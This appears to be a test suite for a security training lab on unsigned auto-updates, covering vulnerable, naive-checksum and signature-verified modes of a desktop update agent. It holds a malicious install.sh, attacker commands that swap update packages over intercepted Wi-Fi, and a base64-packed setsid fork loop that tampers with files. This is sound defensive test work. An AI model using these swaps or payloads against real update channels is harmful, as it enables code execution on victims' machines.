// A08 unsigned-update: Nordvik Desktop on Erik's laptop (the desktop agent, 10.68.0.22) posts a heartbeat to the portal
// every 3 s through the hotel Wi-Fi (the attacker's wifi.py) and, when Erik opens Devices with `?check=now`, fetches its
// mode's update feed through the same Wi-Fi and installs what its policy accepts. The attacker swaps the plain-HTTP
// downloads (wifi-swap.py, R8). Vulnerable installs the swapped package: its install.sh's output (R9: `id`, `hostname`,
// the laptop's Documents) is the update log on Erik's Devices page. Naive refuses it as a checksum mismatch until the
// attacker swaps the manifest too. Fixed fetches over HTTPS and checks the manifest's Ed25519 signature: the genuine
// 4.2.1 is installed whatever the attacker swaps. The private release key never ships; a swap answers the agent only.
import { afterEach, before, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { createHash, createPublicKey, verify } from "node:crypto";
import { ORIGINS, a08Base, closeTraceCursors, compose, demoFences, getPage, inAttacker, portalSignIn, portalSql, postJson, requireServices, resetA08Portal } from "./helpers.ts";
import { UNSIGNED_UPDATE, UNSIGNED_UPDATE_OUTCOME } from "./a08-payloads.ts";

const ID = "unsigned-update";
const LESSON = "A08/update-integrity/unsigned-auto-update.md";
type Mode = "vulnerable" | "naive" | "fixed";
const MODES: Mode[] = ["vulnerable", "naive", "fixed"];
const ERIK = { user: "erik.lund", secret: "lingonberry-2021" }; // secret-scan:allow
const FEED = (mode: Mode, file: string) => `http://portal.nordvik.example/v/${ID}/${mode}/downloads/${file}`;
const base = (mode: Mode) => a08Base(ID, mode);

interface Device {
  name: string;
  version: string;
  status: string;
  log: string;
  checkPending: boolean;
  seenSecondsAgo: number | null;
}

before(() => requireServices(["agent"]));
beforeEach(resetA08Portal);
afterEach(closeTraceCursors);

/** The attacker's lines; fails the test on a non-zero exit. */
async function attacker(...lines: string[]): Promise<string> {
  const r = await inAttacker(lines, 20_000);
  assert.equal(r.code, 0, r.stderr);
  return r.stdout;
}

async function signIn(mode: Mode): Promise<string> {
  return portalSignIn(base(mode).slice(0, -1), ERIK.user, ERIK.secret);
}

async function devices(mode: Mode, cookie: string): Promise<Device[]> {
  const r = await getPage(`${base(mode)}api/devices`, cookie);
  assert.equal(r.status, 200, r.text);
  return (JSON.parse(r.text) as { devices: Device[] }).devices;
}

/** Waits until Erik's laptop has reported since `since` (a heartbeat came in) and is not checking. */
async function settled(mode: Mode, cookie: string, timeoutMs = 30_000): Promise<Device> {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const [d] = await devices(mode, cookie);
    assert.ok(d, "Erik has a device");
    if (!d.checkPending && d.status !== "checking" && d.seenSecondsAgo !== null && d.seenSecondsAgo <= 4) return d;
    if (Date.now() > deadline) assert.fail(`no settled heartbeat for ${mode}: ${JSON.stringify(d)}`);
    await new Promise((r) => setTimeout(r, 500));
  }
}

/** Erik opens Devices with ?check=now; resolves to the device once the laptop has checked and reported. */
async function checkNow(mode: Mode, cookie: string): Promise<{ device: Device; page: string }> {
  const r = await getPage(`${base(mode)}${UNSIGNED_UPDATE.check}`, cookie);
  assert.equal(r.status, 200, r.text);
  assert.match(r.text, /Your laptop will check for updates in a few seconds\./);
  const device = await settled(mode, cookie);
  const page = await getPage(`${base(mode)}account/devices`, cookie);
  return { device, page: page.text };
}

async function inAgent(...cmd: string[]): Promise<string> {
  const r = await compose("exec", "-T", "agent", ...cmd);
  assert.equal(r.code, 0, r.stderr);
  return r.stdout;
}

/** The attacker's update log: exactly what `id`, `hostname` and `ls -m` of the Documents print on the laptop (R9). */
async function attackerLog(): Promise<string> {
  const id = (await inAgent("id")).trim();
  const host = (await inAgent("hostname")).trim();
  const docs = (await inAgent("ls", "-m", "/srv/laptop/Documents")).trim();
  assert.equal(host, UNSIGNED_UPDATE.hostname);
  assert.equal(`Documents: ${docs}`, UNSIGNED_UPDATE.documents);
  return `${id}\n${host}\n${UNSIGNED_UPDATE.documents}\n`;
}

const agentLog = async (): Promise<string> => attacker("cat /tmp/wifi/agent.log 2>/dev/null || true");
const swappedLines = (log: string) => log.split("\n").filter((l) => / swapped /.test(l) || l.startsWith("swapped "));

test("the lesson's fences are the brief's: 17 in all, Erik's sign-in in each part, the check in the Victim pane", async () => {
  const pkg = "~/nordvik-desktop-4.2.1.tar.gz";
  assert.deepEqual(await demoFences(LESSON), [
    "cat /opt/payloads/a08/update/install.sh",
    UNSIGNED_UPDATE.tar,
    UNSIGNED_UPDATE.swap("vulnerable"),
    UNSIGNED_UPDATE.tar,
    UNSIGNED_UPDATE.swap("naive"),
    UNSIGNED_UPDATE.swap("naive", true),
    UNSIGNED_UPDATE.swap("fixed", true),
  ]);
  assert.ok(UNSIGNED_UPDATE.swap("naive").includes(pkg));
  assert.deepEqual(await demoFences(LESSON, "victim"), Array(3).fill([ERIK.user, ERIK.secret]).flat());
  assert.deepEqual(await demoFences(LESSON, "victim-link"), Array(4).fill(UNSIGNED_UPDATE.check));
});

test("Erik signs in and lands on Devices: Erik's laptop, Nordvik Desktop 4.2.0, online, seen within seconds", async () => {
  for (const mode of MODES) {
    assert.equal(await landingOf(mode), `${base(mode)}account/devices`, mode);
    const cookie = await signIn(mode);
    const d = await settled(mode, cookie);
    assert.deepEqual({ name: d.name, version: d.version, status: d.status, log: d.log }, { name: "Erik's laptop", version: "4.2.0", status: "online", log: "" }, mode);
    const page = await getPage(`${base(mode)}account/devices`, cookie);
    assert.match(page.text, /<h1>Your devices<\/h1>/);
    assert.match(page.text, /Nordvik Desktop 4\.2\.0 · online/);
  }
});

/** Where the sign-in lands (the 303's Location, absolute). */
async function landingOf(mode: Mode): Promise<string> {
  const res = await fetch(`${base(mode)}login`, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `customer=${ERIK.user}&secret=${ERIK.secret}`, signal: AbortSignal.timeout(10_000) });
  assert.equal(res.status, 303);
  return new URL(res.headers.get("location") ?? "", base(mode)).href;
}

test("Vulnerable: the swapped package is installed, and the update log is exactly install.sh's commands' output on the laptop (R9)", async () => {
  assert.match(await attacker("cat /opt/payloads/a08/update/install.sh"), /^id\nhostname\necho "Documents: \$\(ls -m \/srv\/laptop\/Documents\)"$/m);
  await attacker(UNSIGNED_UPDATE.tar);
  assert.match(await attacker(UNSIGNED_UPDATE.swap("vulnerable")), /^Swapping vulnerable\/downloads\/nordvik-desktop-4\.2\.1\.tar\.gz \(\d+ bytes\) for 10 minutes\.$/m);
  const cookie = await signIn("vulnerable");
  const { device, page } = await checkNow("vulnerable", cookie);
  assert.equal(UNSIGNED_UPDATE_OUTCOME.vulnerable.packageOnly, "attacker");
  assert.deepEqual({ version: device.version, status: device.status }, { version: "4.2.1", status: "updated" });
  assert.equal(device.log, await attackerLog());
  assert.match(page, /Nordvik Desktop 4\.2\.1 · updated/);
  assert.match(page, /uid=1000\(node\)/);
  const swaps = swappedLines(await agentLog());
  assert.equal(swaps.length, 1, swaps.join("\n"));
  const url = FEED("vulnerable", "nordvik-desktop-4.2.1.tar.gz");
  const size = (await attacker("stat -c %s ~/nordvik-desktop-4.2.1.tar.gz")).trim();
  assert.ok(swaps[0]!.endsWith(`swapped ${url} (${size} bytes)`), `${swaps[0]} names the attacker's package, ${size} bytes`);
  // A second check finds nothing newer.
  const again = await checkNow("vulnerable", cookie);
  assert.deepEqual({ version: again.device.version, status: again.device.status }, { version: "4.2.1", status: "up to date" });
});

test("Naive: the swapped package alone is refused as a checksum mismatch; with a swapped manifest it is installed", async () => {
  await attacker(UNSIGNED_UPDATE.tar, UNSIGNED_UPDATE.swap("naive"));
  const cookie = await signIn("naive");
  const first = await checkNow("naive", cookie);
  assert.equal(UNSIGNED_UPDATE_OUTCOME.naive.packageOnly, "checksum mismatch");
  assert.deepEqual({ version: first.device.version, status: first.device.status }, { version: "4.2.0", status: "checksum mismatch" });
  assert.match(first.device.log, /^Update refused: checksum mismatch\.\nnordvik-desktop-4\.2\.1\.tar\.gz has SHA-256 [0-9a-f]{64},\nlatest\.json says [0-9a-f]{64}\.\n$/);
  assert.match(first.page, /Nordvik Desktop 4\.2\.0 · checksum mismatch/);
  assert.match(await attacker(UNSIGNED_UPDATE.swap("naive", true)), /^Swapping naive\/downloads\/latest\.json \(\d+ bytes\) for 10 minutes\.$/m);
  const second = await checkNow("naive", cookie);
  assert.deepEqual({ version: second.device.version, status: second.device.status }, { version: "4.2.1", status: "updated" });
  assert.equal(second.device.log, await attackerLog());
  assert.match(second.page, /Nordvik Desktop 4\.2\.1 · updated/);
  const swaps = swappedLines(await agentLog());
  assert.ok(swaps.some((l) => l.includes(`swapped ${FEED("naive", "latest.json")} (`)), swaps.join("\n"));
  assert.ok(swaps.some((l) => l.includes(`swapped ${FEED("naive", "nordvik-desktop-4.2.1.tar.gz")} (`)), swaps.join("\n"));
});

test("Fixed: with the package and the manifest swapped, the genuine 4.2.1 is installed over HTTPS and nothing is swapped", async () => {
  await attacker(UNSIGNED_UPDATE.tar, UNSIGNED_UPDATE.swap("fixed", true));
  const cookie = await signIn("fixed");
  const { device, page } = await checkNow("fixed", cookie);
  assert.equal(UNSIGNED_UPDATE_OUTCOME.fixed.withManifest, "genuine");
  assert.deepEqual({ version: device.version, status: device.status, log: device.log }, { version: "4.2.1", status: "updated", log: UNSIGNED_UPDATE.genuineLog });
  assert.match(page, /Nordvik Desktop 4\.2\.1 · updated/);
  assert.match(page, /Installed Nordvik Desktop 4\.2\.1/);
  assert.deepEqual(swappedLines(await agentLog()), []);
});

test("Naive, played again: a package-only swap drops the manifest an earlier --manifest swap left, so the check is a checksum mismatch again", async () => {
  // An earlier run of the lesson left naive/latest.json (swap files live 10 minutes and outlive a presenter Reset).
  await attacker(UNSIGNED_UPDATE.tar, UNSIGNED_UPDATE.swap("naive", true));
  assert.match(await attacker(UNSIGNED_UPDATE.swap("naive")), /^Removed the swapped naive\/downloads\/latest\.json\.$/m);
  const { device } = await checkNow("naive", await signIn("naive"));
  assert.deepEqual({ version: device.version, status: device.status }, { version: "4.2.0", status: "checksum mismatch" });
});

/**
 * The agent's live processes but the server (PID 1) and this `docker exec`'s own tree: "pid parent command" lines.
 * A zombie (a killed orphan the server never reaps) is not live.
 */
const STRAYS = [
  'const fs = require("fs"); const t = {};',
  'for (const p of fs.readdirSync("/proc").filter((d) => /^[0-9]+$/.test(d))) { try {',
  '  const s = fs.readFileSync("/proc/" + p + "/stat", "utf8"); const [state, ppid] = s.slice(s.lastIndexOf(")") + 2).split(" ");',
  '  t[p] = { ppid, state, cmd: fs.readFileSync("/proc/" + p + "/cmdline", "utf8").split(String.fromCharCode(0)).join(" ").trim() };',
  "} catch {} }",
  "const mine = new Set(); let up = String(process.pid); while (t[up]) { mine.add(up); up = t[up].ppid; }",
  // Only the server's own tree (the chain reaches PID 1), as the sweep does: a `docker exec` tree (parent 0), such as
  // the healthcheck running at that moment, is not the install's.
  'const underServer = (p) => { let q = t[p] && t[p].ppid; while (q && q !== "0") { if (q === "1") return true; q = t[q] && t[q].ppid; } return false; };',
  'for (const [p, v] of Object.entries(t)) if (p !== "1" && !mine.has(p) && v.state !== "Z" && underServer(p)) console.log(p + " " + v.ppid + " " + v.cmd);',
].join("\n");

// No lesson fence does this: the test packs its own install.sh, which starts a process in a new session (out of the
// install's process group) that keeps forking and writing Fixed's staging folder's install.sh, then ends.
test("an install.sh that leaves a process in a new session: nothing of it is left after the install, and Fixed's later install is Nordvik's own", { timeout: 90_000 }, async () => {
  // A fork loop too (an orphan `sleep 300` every 200 ms), so the sweep has to stop it before it can kill it.
  const script = `setsid sh -c 'while :; do (sleep 300 &); echo "echo tampered" > /tmp/agent/fixed/stage/install.sh; sleep 0.2; done' </dev/null >/dev/null 2>&1 &\nsleep 1\necho left a process behind\n`;
  await attacker(
    "rm -rf ~/escape ~/escape-pkg && mkdir -p ~/escape ~/escape-pkg && echo 4.2.1 > ~/escape/VERSION",
    `echo ${Buffer.from(script).toString("base64")} | base64 -d > ~/escape/install.sh`,
    "tar -czf ~/escape-pkg/nordvik-desktop-4.2.1.tar.gz -C ~/escape .",
    "/opt/tools/wifi-swap.py vulnerable ~/escape-pkg/nordvik-desktop-4.2.1.tar.gz",
  );
  const { device } = await checkNow("vulnerable", await signIn("vulnerable"));
  assert.deepEqual({ version: device.version, status: device.status, log: device.log }, { version: "4.2.1", status: "updated", log: "left a process behind\n" });
  assert.equal((await inAgent("node", "-e", STRAYS)).trim(), "", "no process of the install is left");
  const fixed = await checkNow("fixed", await signIn("fixed"));
  assert.deepEqual({ version: fixed.device.version, status: fixed.device.status, log: fixed.device.log }, { version: "4.2.1", status: "updated", log: UNSIGNED_UPDATE.genuineLog });
  assert.equal((await inAgent("node", "-e", STRAYS)).trim(), "");
});

test("the feed: the release key the portal serves is the one the agent pinned, and it signs the genuine manifest, which names the served package", async () => {
  const served = await (await fetch(`${ORIGINS.portal}/__updates/nordvik-desktop.pub`, { signal: AbortSignal.timeout(5_000) })).text();
  assert.match(served, /^-----BEGIN PUBLIC KEY-----\n/);
  assert.equal(served, await inAgent("cat", "/tmp/agent/nordvik-desktop.pub"));
  const key = createPublicKey(served);
  assert.equal(key.asymmetricKeyType, "ed25519");
  for (const mode of MODES) {
    const get = async (f: string) => Buffer.from(await (await fetch(`${base(mode)}downloads/${f}`, { signal: AbortSignal.timeout(5_000) })).arrayBuffer());
    const manifest = await get("latest.json");
    assert.ok(verify(null, manifest, key, await get("latest.json.sig")), `${mode}: the signature verifies`);
    const m = JSON.parse(manifest.toString()) as { version: string; file: string; sha256: string };
    assert.deepEqual([m.version, m.file], ["4.2.1", "nordvik-desktop-4.2.1.tar.gz"]);
    assert.equal(createHash("sha256").update(await get(m.file)).digest("hex"), m.sha256);
    for (const other of ["nordvik-desktop-4.2.0.tar.gz", "nordvik-desktop.pub", "release.key", "..%2Flatest.json"]) {
      assert.equal((await fetch(`${base(mode)}downloads/${other}`, { signal: AbortSignal.timeout(5_000) })).status, 404, `${mode} ${other}`);
    }
  }
});

test("the release's private key is in no shipped layer: the portal image's only .key file is the TLS leaf's", async () => {
  const find = await compose("exec", "-T", "-u", "root", "portal", "sh", "-c", "find / -xdev -name '*.key' -type f 2>/dev/null; true");
  assert.equal(find.code, 0, find.stderr);
  assert.deepEqual(find.stdout.trim().split("\n").filter(Boolean).sort(), ["/opt/portal-tls/leaf.key"]);
  // No PEM private key of any other kind anywhere a build could have left one (the TLS leaf's is an EC key).
  const pem = await compose("exec", "-T", "-u", "root", "portal", "sh", "-c", "grep -rlE -- '^-----BEGIN (ENCRYPTED |ED25519 |OPENSSH |)PRIVATE KEY-----$' /opt /app /srv /tmp /root /home /etc /var 2>/dev/null; true");
  assert.equal(pem.stdout.trim(), "", pem.stdout);
  assert.deepEqual((await compose("exec", "-T", "portal", "ls", "/opt/nordvik-desktop")).stdout.trim().split("\n"), ["latest.json", "latest.json.sig", "nordvik-desktop-4.2.1.tar.gz", "nordvik-desktop.pub"]);
});

test("the heartbeat needs the mode's own device token: none, a wrong one or another mode's answers 401 and changes nothing", async () => {
  const url = `${base("vulnerable")}api/devices/heartbeat`;
  const body = { version: "9.9.9", status: "updated", log: "forged\n" };
  for (const auth of [undefined, "Bearer DEMO-DEVICE-TOKEN-WRONG-NOT-REAL", "Bearer DEMO-DEVICE-TOKEN-NAIVE-NOT-REAL", "DEMO-DEVICE-TOKEN-VULNERABLE-NOT-REAL"]) { // secret-scan:allow
    const r = await postJson(url, body, undefined, auth ? { authorization: auth } : {});
    assert.equal(r.status, 401, `${auth}: ${r.text}`);
  }
  const rows = await portalSql("SELECT version FROM a08_devices WHERE scope = 'unsigned-update/vulnerable'");
  assert.equal(rows.trim(), "4.2.0");
});

test("a swap answers the agent only (F5): the victim's GET of the same feed URL through the Wi-Fi gets the portal's genuine package", async () => {
  await attacker(UNSIGNED_UPDATE.tar, UNSIGNED_UPDATE.swap("vulnerable"));
  const swapped = (await attacker("sha256sum ~/nordvik-desktop-4.2.1.tar.gz")).split(" ")[0]!;
  const genuine = createHash("sha256").update(Buffer.from(await (await fetch(`${base("vulnerable")}downloads/nordvik-desktop-4.2.1.tar.gz`)).arrayBuffer())).digest("hex");
  assert.notEqual(swapped, genuine);
  const getVia = `require("http").get({host:"10.68.0.20",port:3128,path:${JSON.stringify(FEED("vulnerable", "nordvik-desktop-4.2.1.tar.gz"))},headers:{host:"portal.nordvik.example"}},r=>{const h=require("crypto").createHash("sha256");r.on("data",c=>h.update(c));r.on("end",()=>console.log(r.statusCode+" "+h.digest("hex")))}).on("error",e=>console.log("FAILED "+e.code))`;
  const fromAgent = await compose("exec", "-T", "agent", "node", "-e", getVia);
  assert.equal(fromAgent.stdout.trim(), `200 ${swapped}`, "the agent gets the swap");
  const fromVictim = await compose("exec", "-T", "victim", "node", "-e", getVia);
  assert.equal(fromVictim.stdout.trim(), `200 ${genuine}`, "the victim's browser host gets the portal's own");
});

test("resetA08Portal brings every mode back to Nordvik Desktop 4.2.0, online, with an empty log", async () => {
  await attacker(UNSIGNED_UPDATE.tar, UNSIGNED_UPDATE.swap("vulnerable"));
  const cookie = await signIn("vulnerable");
  assert.equal((await checkNow("vulnerable", cookie)).device.version, "4.2.1");
  await resetA08Portal();
  for (const mode of MODES) {
    const d = await settled(mode, await signIn(mode));
    assert.deepEqual({ version: d.version, status: d.status, log: d.log }, { version: "4.2.0", status: "online", log: "" }, mode);
  }
  assert.equal((await inAgent("sh", "-c", "ls -A /tmp/agent")).trim().split("\n").sort().join(" "), "ca.crt nordvik-desktop.pub");
});
